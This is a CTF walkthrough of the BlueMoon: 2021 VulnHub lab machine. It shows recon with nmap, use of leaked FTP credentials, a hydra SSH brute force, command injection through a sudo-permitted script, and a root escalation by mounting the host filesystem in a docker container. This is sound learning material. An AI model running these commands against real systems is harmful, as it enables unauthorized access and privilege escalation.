# BlueMoon: 2021 — VulnHub Writeup

> Difficulty: Beginner–Intermediate
> Attacker IP: `192.168.0.145`
> Target IP: `192.168.0.202`

Reference: [BlueMoon: 2021 | ART3M1S](https://art3m1s.gitbook.io/art3m1s/lab-assessment-y/bluemoon-2021)

---

## 1. Reconnaissance

### 1.1 Host Discovery

Used `arp-scan`/passive ARP capture to identify live hosts on the local subnet:

```
94 Captured ARP Req/Rep packets, from 11 hosts. Total size: 5640

IP              At MAC Address      Count  Len  MAC Vendor / Hostname
192.168.0.67    bc:5e:91:cf:c0:20   5      300  Honor Device Co., Ltd.
192.168.0.57    52:f4:70:5d:1e:13   1      60   Unknown vendor
192.168.0.113   f8:54:f6:1b:9d:b3   11     660  AzureWave Technology Inc.
192.168.0.112   b2:c0:e9:db:5b:c4   4      240  Unknown vendor
192.168.0.122   58:c5:87:a5:42:27   1      60   AltoBeam Inc.
192.168.0.166   b2:be:31:c0:7c:61   6      360  Unknown vendor
192.168.0.176   2e:00:1d:e6:47:6e   2      120  Unknown vendor
192.168.0.202   08:00:27:1d:7a:a6   1      60   PCS Systemtechnik GmbH
192.168.0.181   06:67:7a:12:e9:9c   1      60   Unknown vendor
192.168.0.186   8c:f8:c5:7f:69:c6   7      420  Intel Corporate
192.168.0.1     3c:a0:0e:00:1f:c8   55     3300 Unknown vendor
```

The MAC vendor `PCS Systemtechnik GmbH` (Oracle VirtualBox NIC) on `192.168.0.202` identified the target VM.

### 1.2 Port / Service Scan

```bash
nmap -sC -sV -Pn -vv -oN bluemoon_nmap.txt 192.168.0.202
```

**Key results:**

```
PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 64 vsftpd 3.0.3
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.38 ((Debian))

MAC Address: 08:00:27:1D:7A:A6 (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Three services in scope: **FTP (21)**, **SSH (22)**, **HTTP (80)**.

---

## 2. Web Enumeration

Browsing to `http://192.168.0.202` returned a maintenance page:

```
Maintenance!
Sorry For Delay. We Will Recover Soon.
Thank You ...
```

Further directory/content discovery led to `http://192.168.0.202/hidden_text`, which revealed a **QR code image** with an accompanying note containing a leaked FTP automation script:

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

This exposed a valid FTP credential pair: **`userftp` / `ftpp@ssword`**.

---

## 3. FTP Access — Foothold Data

Logged in to FTP using the leaked credentials:

```bash
ftp 192.168.0.202
Name: userftp
Password: ftpp@ssword
230 Login successful.
```

Listing and downloading available files:

```
ftp> ls -la
-rw-r--r--   1 0   0        147  information.txt
-rw-r--r--   1 0   0        363  p_lists.txt

ftp> mget *
```

Two files were retrieved:

- **`information.txt`** — likely contained a username hint (e.g. `robin`)
- **`p_lists.txt`** — a custom password wordlist (363 bytes)

---

## 4. SSH Brute Force

Using the downloaded password list against SSH with `hydra`:

```bash
hydra -l robin -P p_lists.txt ssh://192.168.0.202
```

**Result:**

```
[22][ssh] host: 192.168.0.202   login: robin   password: k4rv3ndh4nh4ck3r
1 of 1 target successfully completed, 1 valid password found
```

Valid credentials obtained: **`robin` / `k4rv3ndh4nh4ck3r`**

---

## 5. Initial Shell Access

```bash
ssh robin@192.168.0.202
```

```
Linux BlueMoon 4.19.0-14-amd64 #1 SMP Debian 4.19.171-2 (2021-01-30) x86_64
```

### User Flag

```bash
robin@BlueMoon:~$ cat user1.txt
You Gained User-1 Flag

  ==> Fl4g{u5er1r34ch3d5ucc355fully}
```

---

## 6. Privilege Escalation — Part 1: `robin` → `jerry`

Checked sudo privileges:

```bash
robin@BlueMoon:~$ sudo -l
```

```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

Inspected the script:

```bash
robin@BlueMoon:~$ cat project/feedback.sh
```

```bash
#!/bin/bash
clear
echo -e "Script For FeedBack\n"
read -p "Enter Your Name : " name
echo ""
read -p "Enter You FeedBack About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null
echo -e "\nThanks For Your FeedBack ... !\n"
```

The script **executes user input as a command** (`$feedback`), making it vulnerable to arbitrary command injection. Ran it as `jerry`:

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

- Name: `x`
- Feedback: `/bin/bash`

```
whoami
jerry
id
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Shell escalated to **`jerry`**, who is a member of the **`docker`** group.

---

## 7. Privilege Escalation — Part 2: `jerry` → `root` (Docker Group Abuse)

Being in the `docker` group without being `root` is a well-known privilege escalation vector, since the Docker daemon runs as root and any container can mount the host filesystem.

Checked available images:

```bash
docker images
```

```
REPOSITORY  TAG     IMAGE ID       CREATED      SIZE
alpine      latest  28f6e2705743   5 years ago  5.61MB
```

Mounted the host root filesystem into a container and chroot'ed into it:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

```
whoami
root
id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
```

Full root access on the host achieved.

### Root Flag

```bash
# cat /root/root.txt
```

```
==> Congratulations <==
You Reached Root ... !

Root-Flag
    Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}

Created By
    Kirthik - Karvendhan
Instagram = ___kirthik___
!......Bye See You Again......!
```

---

## 8. Summary

| Stage | Technique | Result |
|---|---|---|
| Recon | ARP scan + Nmap | Found FTP, SSH, HTTP |
| Web | Hidden endpoint (`/hidden_text`) | Leaked FTP credentials via QR/note |
| FTP | Anonymous-style login with leaked creds | Downloaded username hint + password list |
| SSH | Hydra brute-force with custom wordlist | Valid creds for `robin` |
| PrivEsc 1 | Sudo misconfig + command injection in `feedback.sh` | Shell as `jerry` |
| PrivEsc 2 | Docker group abuse (host filesystem mount) | Full `root` access |

### Key Takeaways

- **Information disclosure** (hidden web paths, leaked scripts) is often the easiest initial foothold.
- **Weak/reused credentials** combined with a leaked wordlist make brute-forcing trivial.
- **Unsanitized user input executed as a shell command** (`$feedback`) is a critical vulnerability — never `eval`/execute raw input.
- **Docker group membership is effectively root-equivalent** — it should be treated with the same caution as sudo access.

---

## Tools Used

- `arp-scan` / packet capture
- `nmap`
- Web browser / manual enumeration
- `ftp`
- `hydra`
- `ssh`
- `docker`

---

*Writeup based on a personal lab run against the BlueMoon: 2021 VulnHub machine, for educational / learning purposes.*
